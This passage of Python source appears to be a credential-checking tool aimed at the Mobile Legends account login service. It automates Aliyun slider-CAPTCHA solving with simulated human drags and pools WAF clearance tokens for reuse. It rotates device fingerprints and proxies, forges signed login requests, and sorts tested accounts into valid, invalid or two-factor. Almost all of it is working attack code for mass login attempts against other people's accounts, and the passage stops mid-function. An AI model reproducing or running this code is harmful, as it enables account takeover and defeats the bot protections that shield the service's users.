    dbg(f"w{wid} sliding {int(dist)}px")
    dragged = await _human_drag(ctx, page, sx, sy, dist)

    solved, reason = False, ("drag_failed" if not dragged else "slider_still_visible")
    if dragged:
        for _ in range(60):
            if verify_ok["value"]:
                solved, reason = True, "verify_confirmed"; break
            try:
                names = {c["name"] for c in await ctx.cookies()}
            except Exception:
                names = set()
            if {n for n in names if n.startswith("acw")} - pre_acw:
                solved, reason = True, "acw_cookie"; break
            try:
                still = await page.evaluate(
                    "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            except Exception:
                still = True
            if not still:
                await asyncio.sleep(0.25)
                try:
                    names = {c["name"] for c in await ctx.cookies()}
                except Exception:
                    names = set()
                if {n for n in names if n.startswith("acw")} - pre_acw:
                    solved, reason = True, "acw_cookie_after_hide"
                else:
                    reason = "hidden_no_cookie"
                break
            await asyncio.sleep(0.08)

    try: page.remove_listener("response", on_response)
    except Exception: pass
    try:
        _note_slider_result(bool(solved))
    except Exception:
        pass
    return solved, reason


async def _poll_login_attempt(page, ctx, wid, promise_var, abort_var,
                              attempt_idx, max_wait_s):
    """Poll one fetch attempt to completion, solving any slider inline.

    Returns (text, solved_once, reason):
      text        — fetch result if it landed ('FETCH_ERR:...' on error)
      solved_once — True if we solved a slider during this attempt
      reason      — debug tag
    """
    started = time.time()
    solved = False
    while time.time() - started < max_wait_s:
        try:
            combined = await page.evaluate("""async(pvar)=>{
                const slider = !!document.getElementById('aliyunCaptcha-sliding-slider');
                if (slider) return {slider:true, res:'__PENDING__'};
                if (!window[pvar]) return {slider:false, res:'__PENDING__'};
                const t = new Promise(r=>setTimeout(()=>r('__PENDING__'), 50));
                const res = await Promise.race([window[pvar], t]);
                return {slider:false, res};
            }""", promise_var)
        except Exception:
            combined = {"slider": False, "res": "__PENDING__"}

        if combined.get("res") and combined["res"] != "__PENDING__":
            return combined["res"], solved, "fetch_done"

        if combined.get("slider"):
            dbg(f"w{wid} attempt{attempt_idx} solving slider...")
            ok, _r = await _solve_waf_in_page(page, ctx, wid)
            if ok:
                dbg(f"w{wid} attempt{attempt_idx} verify confirmed")
                solved = True
                # After a successful drag the Aliyun SDK typically re-submits
                # the form automatically. Give it up to 8s to fire before
                # declaring this attempt dead (outer loop then re-fires).
                re_submit_deadline = time.time() + 8
                while time.time() < re_submit_deadline:
                    try:
                        combined2 = await page.evaluate("""async(pvar)=>{
                            if (!window[pvar]) return {slider:false, res:'__PENDING__'};
                            const t = new Promise(r=>setTimeout(()=>r('__PENDING__'), 100));
                            const res = await Promise.race([window[pvar], t]);
                            return {slider:!!document.getElementById('aliyunCaptcha-sliding-slider'), res};
                        }""", promise_var)
                    except Exception:
                        combined2 = {"slider": False, "res": "__PENDING__"}
                    if combined2.get("res") and combined2["res"] != "__PENDING__":
                        return combined2["res"], solved, "post_solve"
                    if combined2.get("slider"):
                        # A fresh slider was issued; try again on this attempt.
                        dbg(f"w{wid} attempt{attempt_idx} new slider post-solve")
                        break
                    await asyncio.sleep(0.1)
                if time.time() >= re_submit_deadline:
                    return None, solved, "post_solve_no_resubmit"
                # else: broke out because new slider appeared — loop the outer
                # while to re-detect and re-drag it
            else:
                dbg(f"w{wid} attempt{attempt_idx} slider solve failed")
                await asyncio.sleep(0.3)

        await asyncio.sleep(POLL_INTERVAL_S)

    return None, solved, "poll_timeout"


# ══════════════════════════════════════════════════════════════════════════
#  BROWSER-BACKED WAF FETCH  (/api/waf probe path)
# ══════════════════════════════════════════════════════════════════════════
async def _async_fetch_waf_browser():
    """Mint a fresh WAF clearance via a warm page. Same per-attempt
    AbortController discipline as _async_browser_login."""
    if not _HAS_BROWSER:
        return None, {}, "browser_not_available", None

    sid = uuid.uuid4().hex[:16]
    dev = random.choice(DEVICES)
    email = 'p_' + ''.join(random.choices(string.ascii_lowercase + string.digits, k=10)) + '@sv.dev'
    pwd   = 'x' + str(random.randint(100, 9999))
    body  = _body3(email, pwd)

    try:
        await _get_waf_browser()
        await _init_warm_pool()
        ctx, page, wid, uses = await _acquire_warm()
    except Exception as e:
        return None, {}, f"pool_acquire:{type(e).__name__}:{str(e)[:120]}", sid

    txt = ""
    try:
        for attempt in range(1, 4):
            # Guard: if the page still has an interstitial/slider from a
            # previous solve attempt, clear it before firing the next fetch.
            # Skipping this guard is the primary cause of non-JSON responses.
            for _gi in range(15):
                try:
                    has_waf = await page.evaluate(
                        "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
                except Exception:
                    has_waf = False
                if not has_waf:
                    break
                dbg(f"w{wid} waf attempt{attempt} waiting for interstitial to clear ({_gi+1}/15)")
                ok_clr, _clr_r = await _solve_waf_in_page(page, ctx, wid)
                if ok_clr:
                    await asyncio.sleep(0.4)
                else:
                    await asyncio.sleep(0.5)

            promise_var = f"__wafPromise{attempt}"
            abort_var   = f"__wafAbort{attempt}"
            fetch_js = _abortable_fetch_js(
                body, var_name=promise_var, abort_var=abort_var,
                timeout_ms=FETCH_TIMEOUT_MS)
            try:
                await page.evaluate(fetch_js)
            except Exception as e:
                dbg(f"w{wid} waf attempt{attempt} eval err: {str(e)[:80]}")
                await asyncio.sleep(0.3)
                continue

            per_attempt_budget = max(15, WAF_FETCH_TIMEOUT_S - 5)
            res, _did_solve, reason = await _poll_login_attempt(
                page, ctx, wid, promise_var, abort_var,
                attempt_idx=attempt, max_wait_s=per_attempt_budget)
            if res:
                txt = res
                break
            try:
                await page.evaluate(_abort_js(promise_var, abort_var))
            except Exception:
                pass
            dbg(f"w{wid} waf attempt{attempt} → {reason}, re-firing")
            await asyncio.sleep(0.2)

        for attempt in range(1, 4):
            try:
                await page.evaluate(_abort_js(f"__wafPromise{attempt}",
                                              f"__wafAbort{attempt}"))
            except Exception:
                pass

        cookies = await _collect_cookies(ctx)
        acw = sorted(n for n in cookies if n.startswith("acw"))
        dbg(f"w{wid} waf cookies after solve: {acw} (total {len(cookies)})")

        try:
            sess = Session(impersonate=dev['imp'], verify=False, proxies=_get_proxy())
            for k, v in cookies.items():
                sess.cookies.set(k, v)
            _store_session(sid, dev, _get_proxy(), _make_ua(dev), sess)
        except Exception:
            pass

        _spawn_rearm(ctx, page, wid, uses)

        if txt and txt.strip().startswith("{"):
            try:
                html = await page.content()
            except Exception:
                html = "<html><body>waf_clear</body></html>"
            return _inject_base(html), cookies, None, sid
        if not txt:
            return None, cookies, "timeout_poll", sid
        if txt.startswith("FETCH_ERR"):
            return None, cookies, txt, sid
        try:
            html = await page.content()
        except Exception:
            html = "<html><body>waf_clear</body></html>"
        return _inject_base(html), cookies, None, sid

    except Exception as e:
        try: _spawn_rearm(ctx, page, wid, uses)
        except Exception: pass
        return None, {}, f"browser_error:{type(e).__name__}:{str(e)[:120]}", sid


def _fetch_waf():
    """Synchronous wrapper. Same 4-tuple as the old function."""
    if not _HAS_BROWSER:
        err = "browser_not_available — install cloakbrowser"
        _log(err, False)
        return None, {}, err, None
    loop = _ensure_waf_loop()
    fut  = asyncio.run_coroutine_threadsafe(_async_fetch_waf_browser(), loop)
    try:
        return fut.result(timeout=WAF_FETCH_TIMEOUT_S + 30)
    except Exception as e:
        return None, {}, f"timeout_or_error:{e}", None

# ══════════════════════════════════════════════════════════════════════════
#  BROWSER-BACKED LOGIN  (fixes R1_BLOCKED on /api/login)
# ══════════════════════════════════════════════════════════════════════════
async def _async_browser_login(account, password, proxy_pw=None, proxy_curl=None):
    """Fire login POST in Chromium warm pool (ALWAYS direct).
    User proxy is applied later via curl_cffi — browser proxy causes
    ERR_TUNNEL_CONNECTION_FAILED on most HTTP proxies.
    """
    if not _HAS_BROWSER:
        return None, {}, "browser_not_available", None

    sid = uuid.uuid4().hex[:16]
    dev = random.choice(DEVICES)
    body = _body3(account, password)
    _dedicated = False

    try:
        await _get_waf_browser()
        await _init_warm_pool()
        ctx, page, wid, uses = await _acquire_warm()
        print(f"  [login] browser warm-pool DIRECT (WAF path)", flush=True)
    except Exception as e:
        return None, {}, f"pool_acquire:{type(e).__name__}:{str(e)[:120]}", sid

    txt = ""
    try:
        for attempt in range(1, 5):
            # Guard: same interstitial-clear check as _async_fetch_waf_browser.
            for _gi in range(15):
                try:
                    has_waf = await page.evaluate(
                        "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
                except Exception:
                    has_waf = False
                if not has_waf:
                    break
                dbg(f"w{wid} login attempt{attempt} waiting for interstitial ({_gi+1}/15)")
                ok_clr, _clr_r = await _solve_waf_in_page(page, ctx, wid)
                if ok_clr:
                    await asyncio.sleep(0.4)
                else:
                    await asyncio.sleep(0.5)

            promise_var = f"__loginPromise{attempt}"
            abort_var   = f"__loginAbort{attempt}"
            fetch_js = _abortable_fetch_js(
                body, var_name=promise_var, abort_var=abort_var,
                timeout_ms=FETCH_TIMEOUT_MS)

            try:
                await page.evaluate(fetch_js)
            except Exception as e:
                dbg(f"w{wid} attempt{attempt} fetch eval err: {str(e)[:80]}")
                await asyncio.sleep(0.3)
                continue

            per_attempt_budget = max(15, WAF_FETCH_TIMEOUT_S - 5)
            res, _did_solve, reason = await _poll_login_attempt(
                page, ctx, wid, promise_var, abort_var,
                attempt_idx=attempt, max_wait_s=per_attempt_budget)
            if res:
                txt = res
                break

            try:
                await page.evaluate(_abort_js(promise_var, abort_var))
            except Exception:
                pass

            if reason in ("post_solve_no_resubmit", "poll_timeout"):
                dbg(f"w{wid} attempt{attempt} → {reason}, re-firing")
                await asyncio.sleep(0.2)
                continue
            else:
                dbg(f"w{wid} attempt{attempt} → {reason}")
                break

        # Clean up any dangling vars
        for attempt in range(1, 5):
            try:
                await page.evaluate(_abort_js(f"__loginPromise{attempt}",
                                              f"__loginAbort{attempt}"))
            except Exception:
                pass

        cookies = await _collect_cookies(ctx)
        acw = sorted(n for n in cookies if n.startswith("acw"))
        dbg(f"w{wid} login cookies after solve: {acw} (total {len(cookies)})")

        try:
            sess = Session(impersonate=dev['imp'], verify=False, proxies=_get_proxy())
            for k, v in cookies.items():
                sess.cookies.set(k, v)
            _store_session(sid, dev, _get_proxy(), _make_ua(dev), sess)
        except Exception:
            pass

        if _dedicated:
            try:
                await ctx.close()
            except Exception:
                pass
        else:
            _spawn_rearm(ctx, page, wid, uses)

        if not txt:
            return None, cookies, "timeout_poll", sid
        if txt.startswith("FETCH_ERR"):
            return None, cookies, txt, sid
        return txt, cookies, None, sid

    except Exception as e:
        try:
            if _dedicated:
                await ctx.close()
            else:
                _spawn_rearm(ctx, page, wid, uses)
        except Exception:
            pass
        return None, {}, f"browser_error:{type(e).__name__}:{str(e)[:120]}", sid


def _browser_login(account, password, proxy_pw=None, proxy_curl=None):
    """Sync wrapper around _async_browser_login()."""
    if not _HAS_BROWSER:
        return None, {}, "browser_not_available", None
    loop = _ensure_waf_loop()
    fut  = asyncio.run_coroutine_threadsafe(
        _async_browser_login(account, password, proxy_pw=proxy_pw, proxy_curl=proxy_curl), loop)
    try:
        return fut.result(timeout=WAF_FETCH_TIMEOUT_S + 60)
    except Exception as e:
        return None, {}, f"timeout_or_error:{e}", None

# * WAF helpers *
def _waf_sign(op, p):
    p = dict(p)
    p["country"] = ""
    l = "".join(
        f"{k}={p[k]}&"
        for k in sorted(p)
        if p[k] is not None and k not in ("only_check", "sms_type")
    )
    return hashlib.md5((l + f"op={op}").encode()).hexdigest()

def _body3(account, pwd):
    p = {"account": account, "md5pwd": hashlib.md5(pwd.encode()).hexdigest()}
    return json.dumps(
        {"op": "new_login_pwd", "sign": _waf_sign("new_login_pwd", p),
         "params": dict(p, country=""), "lang": "en"},
        separators=(",", ":"),
    )

def _classify(t):
    t = str(t).lstrip()
    if t.startswith("{"):
        return "JSON"
    if "potential threats to the server" in t or "<title>405</title>" in t:
        return "BLOCKED"
    if "AliyunCaptcha" in t or "sceneId" in t:
        return "SLIDER"
    if "renderData" in t:
        return "COMPUTE"
    low = t.lower()
    if "<title>403" in low or "access denied" in low:
        return "BLOCKED403"
    if "too many" in low or "rate limit" in low or "\u9891\u7e41" in t:
        return "RATELIMIT"
    if "<html" in low or "<!doctype" in low:
        return "HTML"
    return "LAIN"

_LAYER_HINT = {
    "LAIN":        "empty/plain-text body (device-token drop or proxy interstitial)",
    "HTML":        "unrecognised HTML (WAF/anti-bot interstitial or CDN error page)",
    "BLOCKED403":  "403 access denied",
    "RATELIMIT":   "rate-limited by WAF",
    "COMPUTE":     "JS anti-bot compute page (needs VM harness)",
    "SLIDER":      "captcha challenge re-issued on login POST",
    "BLOCKED":     "405 request-blocked page",
}

def _describe(text, limit=200):
    """Short, log-safe fingerprint of a response body."""
    t = str(text or "")
    snip = t[:limit].replace("\n", " ").replace("\r", " ")
    body = ""
    try:
        j = json.loads(t) if t.lstrip().startswith("{") else None
        if isinstance(j, dict):
            keys = [k for k in ("code", "message", "msg", "error", "Error") if k in j]
            body = " ".join(f"{k}={j[k]}" for k in keys)[:120]
    except Exception:
        pass
    return f"len={len(t)} head={snip!r}" + (f" json<{body}>" if body else "")

def _inject_base(html):
    if "<base" not in html.lower():
        base = '<base href="%s">' % (LOGIN_URL + '/')
        mh = re.search(r"<head[^>]*>", html, re.I)
        if mh:
            html = html[:mh.end()] + base + html[mh.end():]
        else:
            html = base + html
    return html

# * PREFETCH *
_PREFETCH_QUEUE = queue.Queue(maxsize=int(os.getenv("WAF_PREFETCH_QUEUE", "48")))
_PREFETCH_TARGET = int(os.getenv("WAF_PREFETCH_TARGET", "24"))
_PREFETCH_MAX_AGE = 50.0
_fetch_throttle_lock = threading.Lock()
_last_fetch_time = 0.0

def _throttled_fetch_waf():
    global _last_fetch_time
    with _fetch_throttle_lock:
        now = time.time()
        elapsed = now - _last_fetch_time
        if elapsed < 0.15:
            time.sleep(0.15 - elapsed)
        _last_fetch_time = time.time()
        return _fetch_waf()

def _prefetch_worker(delay_startup=0.0):
    if delay_startup > 0:
        time.sleep(delay_startup)
    while True:
        try:
            with pending_logins_lock:
                has_pending = any(e['status'] == 'pending' for e in pending_logins.values())
            if has_pending and _PREFETCH_QUEUE.qsize() < _PREFETCH_TARGET:
                res = _throttled_fetch_waf()
                if res and res[0]:
                    _PREFETCH_QUEUE.put((res, time.time()))
                    print(f"  \033[96m[PREFETCH POOL] +1 Slider (siap={_PREFETCH_QUEUE.qsize()}/{_PREFETCH_TARGET})\033[0m", flush=True)
                else:
                    time.sleep(0.2)
            else:
                time.sleep(0.1)
        except Exception:
            time.sleep(0.5)

_prefetch_started = False
_prefetch_lock = threading.Lock()

def _ensure_prefetch_pool():
    global _prefetch_started
    with _prefetch_lock:
        if not _prefetch_started:
            _prefetch_started = True
            for i in range(4):
                t = threading.Thread(target=_prefetch_worker, args=(i * 0.15,), daemon=True)
                t.start()

# * /api/waf *
@app.route('/api/waf')
def api_waf():
    cnt, need_reset = _bump_cycle()
    if need_reset:
        drained = 0
        while not _PREFETCH_QUEUE.empty():
            try:
                _PREFETCH_QUEUE.get_nowait()
                drained += 1
            except Exception:
                break
        with pending_logins_lock:
            n_pending = len(pending_logins)
        print(f"  \033[93m* CYCLE BOUNDARY #{cnt} * drained={drained} pending_kept={n_pending}\033[0m", flush=True)
        return jsonify({
            'ok': False, 'error': 'cycle_reset',
            'detail': f'cycle #{cnt} boundary - reload page',
            'cycle_count': cnt, 'cycle_every': CYCLE_EVERY,
        }), 200

    with pending_logins_lock:
        for entry in pending_logins.values():
            if entry['status'] == 'pending':
                entry['status'] = 'solving'
                pid = entry['id']
                html = entry['waf_html']
                cookies = entry['cookies']
                sid = pid
                with waf_sessions_lock:
                    waf_sessions[sid] = {
                        'sess': entry['sess'],
                        'dev': entry['dev'],
                        'proxy': entry['proxy'],
                        'ua': entry['ua'],
                        'ts': time.time(),
                    }
                print(f"  \033[96m[API /api/waf] SERVING PENDING [{pid}] {entry['account'][:20]} (cycle={cnt})\033[0m", flush=True)
                return jsonify({'ok': True, 'html': html, 'cookies': cookies, 'sid': sid,
                                'pending_id': pid, 'login_body': entry['body'], 'cycle_count': cnt})

    # No pending login waiting — mint a fresh clearance from a warm page.
    html, cookies, err, sid = _fetch_waf()
    if not html:
        return jsonify({
            'ok': False, 'error': 'fetch_failed',
            'detail': err or 'unknown',
            'cycle_count': cnt,
        }), 502
    with waf_sessions_lock:
        if sid and sid not in waf_sessions:
            try:
                dev = random.choice(DEVICES)
                sess = Session(impersonate=dev['imp'], verify=False, proxies=_get_proxy())
                for k, v in (cookies or {}).items():
                    sess.cookies.set(k, v)
                waf_sessions[sid] = {
                    'sess': sess, 'dev': dev, 'proxy': _get_proxy(),
                    'ua': _make_ua(dev), 'ts': time.time(),
                }
            except Exception:
                pass
    return jsonify({'ok': True, 'html': html, 'cookies': cookies, 'sid': sid,
                    'cycle_count': cnt})

# * /api/token *
@app.route('/api/token', methods=['POST'])
def api_recv_token():
    global total_ok
    d = request.get_json(force=True)
    if not d or not d.get('u_asig'):
        return jsonify({'ok': True})

    sig = d['u_asig']
    sid = d.get('sid')
    pending_id = d.get('pending_id')

    if pending_id:
        target = None
        with pending_logins_lock:
            _e = pending_logins.get(pending_id)
            if _e and _e['status'] == 'solving':
                target = _e
        if not target:
            print(f"  \033[93m* TOKEN pending_id={pending_id} not in 'solving' state * ignoring (stale solve)\033[0m", flush=True)
            return jsonify({'ok': False, 'error': 'pending_mismatch'})

        age = time.time() - target.get('ts', time.time())
        if age > TOKEN_EXPIRY:
            print(f"  \033[93m* POST-SOLVE SKIPPED [{pending_id}] {target['account'][:20]} * solve is {age:.0f}s old (limit {TOKEN_EXPIRY}s)\033[0m", flush=True)
            with pending_logins_lock:
                target['status'] = 'done'
                target['result'] = {'ok': False, 'error': 'stale_token', 'retryable': True,
                                    'detail': f'token age {age:.0f}s > {TOKEN_EXPIRY}s'}
            return jsonify({'ok': True, 'pending_login': True})

        full_url = d.get('full_url', '')
        if full_url:
            login_url = re.sub(r'^https?://localhost(?::\d+)?', LOGIN_URL.rstrip('/'), full_url)
        else:
            u_atoken = d.get('u_atoken', '')
            u_asig = d.get('u_asig', '')
            login_url = LOGIN_URL + '/?u_atoken=' + _url_quote(u_atoken, safe='') + '&u_asig=' + _url_quote(u_asig, safe='')

        sess = target['sess']
        headers = target['headers']
        body = target['body']
        proxy_short = target['proxy']['https'].split('@')[-1] if target['proxy'] else 'direct'

        pin = target.get('mint_cookies') or {}
        try:
            sess.cookies.clear()
        except Exception:
            pass
        for k, v in pin.items():
            sess.cookies.set(k, v)
        for k, v in (d.get('cookies') or {}).items():
            if k not in pin:
                sess.cookies.set(k, v)

        print(f"  \033[94m-> POST-SOLVE LOGIN [{pending_id}] {target['account'][:20]} proxy={proxy_short} cookies={sorted(pin)}\033[0m", flush=True)

        try:
            r = sess.post(login_url, headers=headers, data=body, timeout=25)
            login_response = r.text
            layer = _classify(login_response)
            print(f"  \033[94m* POST-SOLVE RESULT [{pending_id}] status={r.status_code} {layer} {_describe(login_response)}\033[0m", flush=True)
            with pending_logins_lock:
                target['status'] = 'done'  # mutate in place – dict ref
                if layer == 'JSON':
                    target['result'] = {'ok': True, 'status_code': r.status_code, 'body': login_response}
                else:
                    target['result'] = {
                        'ok': False,
                        'error': f'post_solve_{layer}',
                        'detail': _LAYER_HINT.get(layer, '') + ' | ' + _describe(login_response),
                        'status_code': r.status_code,
                        'body': login_response[:4000],
                        'retryable': True,
                    }
        except Exception as e:
            err = f"post_solve_request_failed: {type(e).__name__}: {e}"
            print(f"  \033[91m* {err}\033[0m", flush=True)
            with pending_logins_lock:
                target['status'] = 'done'
                target['result'] = {'ok': False, 'error': err, 'retryable': True}

        return jsonify({'ok': True, 'pending_login': True})

    dev_info = None
    if sid:
        with waf_sessions_lock:
            if sid in waf_sessions:
                dev_info = waf_sessions[sid].get('dev')
    if dev_info:
        d['device'] = dev_info['model']
        d['impersonate'] = dev_info['imp']
        d['cv'] = dev_info['cv']
        d['brand'] = dev_info['brand']
        d['ver'] = dev_info['ver']
    with lock:
        if sig in known_sigs:
            _log(f"* Duplicate token skipped: {sig[:20]}...", False)
            return jsonify({'ok': True, 'duplicate': True})
        known_sigs.add(sig)
        d['_added'] = time.time()
        token_pool.append(d)
        total_ok += 1
    _log(f"* #{total_ok} asig={sig[:24]}...")
    print(f"  \033[92m* Token #{total_ok}\033[0m * {sig[:30]}...", flush=True)
    _save_token_url(d)
    return jsonify({'ok': True})

@app.route('/api/fail', methods=['POST'])
def api_recv_fail():
    global total_fail
    total_fail += 1
    _log("* Failed", False)
    return jsonify({'ok': True})


@app.route('/api/verdict', methods=['POST'])
def api_recv_verdict():
    """Checker reports one account's outcome: valid | invalid | error."""
    global total_valid, total_invalid
    d = request.get_json(force=True, silent=True) or {}
    kind = (d.get('kind') or '').lower()
    if kind not in ('valid', 'invalid', 'error'):
        return jsonify({'ok': False, 'error': 'bad_kind'}), 400
    with lock:
        if kind == 'valid':
            total_valid += 1
        elif kind == 'invalid':
            total_invalid += 1
    fired = record_login_verdict(kind)
    return jsonify({'ok': True, 'reset': fired})


@app.route('/api/tokens')
def api_consume():
    _track_consumer(request.remote_addr)
    now = time.time()
    with lock:
        while token_pool and (now - token_pool[0].get('_added', now)) > TOKEN_EXPIRY:
            expired = token_pool.popleft()
            _log(f"* Token expired: {expired.get('u_asig','?')[:20]}...", False)
        if not token_pool:
            return jsonify({'error': 'empty'}), 503
        t = token_pool.popleft()
        used_sigs.add(t.get('u_asig', ''))
    return jsonify({
        'u_atoken': t.get('u_atoken', ''),
        'u_asig':   t.get('u_asig', ''),
        'cookies':  t.get('cookies', {}),
        'ts':       t.get('ts', 0),
        'device':   t.get('device', ''),
        'impersonate': t.get('impersonate', 'chrome'),
        'cv':       t.get('cv', ''),
        'brand':    t.get('brand', ''),
        'ver':      t.get('ver', ''),
    })

@app.route('/api/token-url')
def api_consume_url():
    _track_consumer(request.remote_addr)
    now = time.time()
    with lock:
        while token_pool and (now - token_pool[0].get('_added', now)) > TOKEN_EXPIRY:
            expired = token_pool.popleft()
            _log(f"* Token expired: {expired.get('u_asig','?')[:20]}...", False)
        if not token_pool:
            return jsonify({'error': 'empty'}), 503
        t = token_pool.popleft()
        used_sigs.add(t.get('u_asig', ''))
    atoken = t.get('u_atoken', '')
    asig = t.get('u_asig', '')
    url = f"{LOGIN_URL}/?u_atoken={atoken}&u_asig={asig}"
    return jsonify({
        'ok': True,
        'url': url,
        'cookies': t.get('cookies', {}),
        'ts': t.get('ts', 0),
        'expires_in': max(0, int(TOKEN_EXPIRY - (now - t.get('_added', now)))),
    })


def _curl_login_with_proxy(account, password, cookies, proxy_curl):
    """POST ML login via curl_cffi using USER proxy + browser cookies."""
    if not proxy_curl:
        return None
    dev = random.choice(DEVICES)
    ua = _make_ua(dev)
    try:
        sess = Session(impersonate=dev.get('imp', 'chrome'), verify=False, proxies=proxy_curl)
    except Exception as e:
        print(f"  [curl_proxy] session fail: {e}", flush=True)
        return None
    for k, v in (cookies or {}).items():
        try:
            sess.cookies.set(k, v)
        except Exception:
            pass
    headers = {
        'Content-Type': 'application/json',
        'Accept': 'application/json, text/plain, */*',
        'User-Agent': ua,
        'X-Requested-With': 'com.mobile.legends',
        'Referer': LOGIN_PAGE,
        'Origin': 'https://mtacc.mobilelegends.com',
    }
    headers.update(_make_sec_headers(dev))
    body = _body3(account, password)
    try:
        print(f"  post api/login ML via USER PROXY {account[:24]}", flush=True)
        # short timeout — bad proxies must not block 45s
        r = sess.post(LOGIN_URL + '/', data=body, headers=headers, timeout=12)
        text = r.text or ''
        layer = _classify(text)
        print(f"  [curl_proxy] status={r.status_code} layer={layer} len={len(text)}", flush=True)
        if layer == 'JSON':
            return ('json', text, r.status_code)
        return None
    except Exception as e:
        err = str(e)
        if '402' in err:
            print(f"  [curl_proxy] err: proxy CONNECT 402 (auth/quota/dead proxy)", flush=True)
        elif 'timed out' in err.lower() or 'timeout' in err.lower() or '(28)' in err:
            print(f"  [curl_proxy] err: proxy timeout (dead/slow proxy)", flush=True)
        else:
            print(f"  [curl_proxy] err: {err[:160]}", flush=True)
        return None

def _try_login_once(account, password, kill_gen_snapshot, proxy_pw=None, proxy_curl=None):
    """Fire one login attempt via the browser-backed login path.

    Order of operations:
      1. Ask the browser to fire the login POST inside a warm page. If the
         WAF injects a slider, it solves it and re-fires — this mints
         acw_sc__v2 alongside acw_tc.
      2. If the browser came back with JSON → it's a normal verdict.
      3. If the browser left a slider visible → queue a pending_login entry
         and wait for SOLVER_JS to finish the drag, then replay via
         /api/token.
    """
    pid = uuid.uuid4().hex[:12]

    # ── Step 1: browser-driven login ──────────────────────────────────────
    txt, cookies, err, sid = _browser_login(account, password, proxy_pw=proxy_pw, proxy_curl=proxy_curl)
    if err:
        print(f"  \033[93m* LOGIN [{pid}] {account[:20]} browser err: {err}\033[0m", flush=True)
        try:
            el = str(err).lower()
            if any(x in el for x in ('r1', 'block', 'waf', 'slider', 'timeout', 'interstitial', 'captcha')):
                _note_waf_hit(True)
        except Exception:
            pass
        return ('retry', f'browser_{err}', None)

    layer = _classify(txt or "")

    # ── Step 2: browser returned JSON → FINAL (do not re-POST via curl)
    # Re-POSTing the same login through proxy was a 2nd request: slow, 402, timeouts.
    # Browser already completed the ML login; body is the real verdict.
    if layer == 'JSON':
        acw = sorted(n for n in cookies if n.startswith("acw"))
        mode = "browser+proxy_requested" if proxy_curl else "browser_direct"
        print(f"  \033[92m* LOGIN [{pid}] {account[:20]} JSON ok mode={mode} cookies={acw}\033[0m", flush=True)
        try:
            _note_waf_hit(False)
        except Exception:
            pass
        return ('json', txt, 200)

    # ── Step 3: browser left a slider → queue for SOLVER_JS to solve ──────
    if layer == 'SLIDER' or 'AliyunCaptcha' in (txt or "") or 'sceneId' in (txt or ""):
        waf_html = _inject_base(txt)
    else:
        # browser non-JSON: try once via user proxy curl if provided
        if proxy_curl and cookies:
            via = _curl_login_with_proxy(account, password, cookies, proxy_curl)
            if via and via[0] == 'json':
                print(f"  \033[92m* LOGIN [{pid}] recovered via USER PROXY after browser R1_{layer}\033[0m", flush=True)
                return via
        print(f"  \033[93m* LOGIN [{pid}] {account[:20]} browser R1_{layer} — retrying\033[0m", flush=True)
        try:
            # BLOCKED / HTML / RATELIMIT / COMPUTE = WAF family
            _note_waf_hit(layer in ('BLOCKED', 'BLOCKED403', 'HTML', 'RATELIMIT', 'COMPUTE', 'LAIN', 'SLIDER') or True)
        except Exception:
            pass
        return ('retry', f'browser_R1_{layer}', None)

    dev = random.choice(DEVICES)
    ua = _make_ua(dev)
    lang_hdr = random.choice(['en-US,en;q=0.9', 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7'])
    proxy = proxy_curl if proxy_curl is not None else _get_proxy()

    try:
        sess = Session(impersonate=dev['imp'], verify=False, proxies=proxy)
    except Exception as e:
        return ('retry', f'session_init:{e}', None)

    for k, v in (cookies or {}).items():
        try:
            sess.cookies.set(k, v)
        except Exception:
            pass

    sec = _make_sec_headers(dev)
    headers = {
        'Content-Type':      'application/json',
        'Accept':            'application/json, text/plain, */*',
        'Accept-Language':   lang_hdr,
        'Origin':            'https://mtacc.mobilelegends.com',
        'Referer':           'https://mtacc.mobilelegends.com/',
        'User-Agent':        ua,
        'X-Requested-With':  'com.mobile.legends',
        'Sec-Fetch-Dest':    'empty',
        'Sec-Fetch-Mode':    'cors',
        'Sec-Fetch-Site':    'same-site',
    }
    headers.update(sec)

    md5pwd = hashlib.md5(password.encode()).hexdigest().lower()
    p = {"account": account, "md5pwd": md5pwd}
    payload = {
        "op": "new_login_pwd",
        "sign": _waf_sign("new_login_pwd", p),
        "params": dict(p, country=""),
        "lang": "en",
    }
    body = json.dumps(payload, separators=(',', ':'))

    entry = {
        'id': pid, 'account': account, 'password': password, 'body': body,
        'sess': sess, 'dev': dev, 'proxy': proxy, 'ua': ua, 'headers': headers,
        'waf_html': waf_html, 'cookies': dict(cookies or {}),
        'mint_cookies': dict(cookies or {}),
        'status': 'pending', 'result': None, 'ts': time.time(),
    }
    with pending_logins_lock:
        pending_logins[pid] = entry  # O(1) insert
    print(f"  \033[96m* LOGIN QUEUED [{pid}] {account[:20]} * waiting for SOLVER_JS drag...\033[0m", flush=True)

    t0 = time.time()
    while time.time() - t0 < 90:
        if _current_kill_gen() != kill_gen_snapshot:
            with pending_logins_lock:
                pending_logins.pop(pid, None)  # O(1) removal
            print(f"  \033[93m* LOGIN [{pid}] aborted by kill_gen bump\033[0m", flush=True)
            return ('retry', 'killed_by_user', None)
        with pending_logins_lock:
            _pe = pending_logins.get(pid)
            if _pe and _pe['status'] == 'done':
                result = _pe['result']
                pending_logins.pop(pid, None)  # O(1)
                return ('done', result, None)
        time.sleep(0.3)

    with pending_logins_lock:
        pending_logins.pop(pid, None)  # O(1) cleanup
    print(f"  \033[91m* LOGIN TIMEOUT [{pid}] {account[:20]} * slider not solved in 90s\033[0m", flush=True)
    _record_timeout()
    return ('retry', 'captcha_timeout', None)


def _parse_json_maybe(payload):
    if isinstance(payload, dict):
        return payload
    if isinstance(payload, (bytes, bytearray)):
        try:
            payload = payload.decode('utf-8', errors='ignore')
        except Exception:
            return {}
    if isinstance(payload, str):
        s = payload.strip()
        if not s:
            return {}
        try:
            return json.loads(s)
        except Exception:
            # sometimes double-wrapped
            try:
                return json.loads(s[s.find('{'):s.rfind('}') + 1])
            except Exception:
                return {'_raw': s[:2000]}
    return {}


def _login_classify_body(body):
    """Return hit | invalid | 2fa | error from ML login JSON body."""
    if not isinstance(body, dict):
        return 'error'
    raw = (json.dumps(body, ensure_ascii=False) + ' ' + str(body.get('message') or '')).lower()
    code = body.get('code')
    try:
        code_i = int(code) if code is not None and str(code).strip() != '' else None
    except Exception:
        code_i = None
    if (
        code_i == 1005
        or 'passwderror' in raw
        or 'error_passwderror' in raw
        or 'wrong password' in raw
        or 'password error' in raw
    ):
        return 'invalid'
    if (
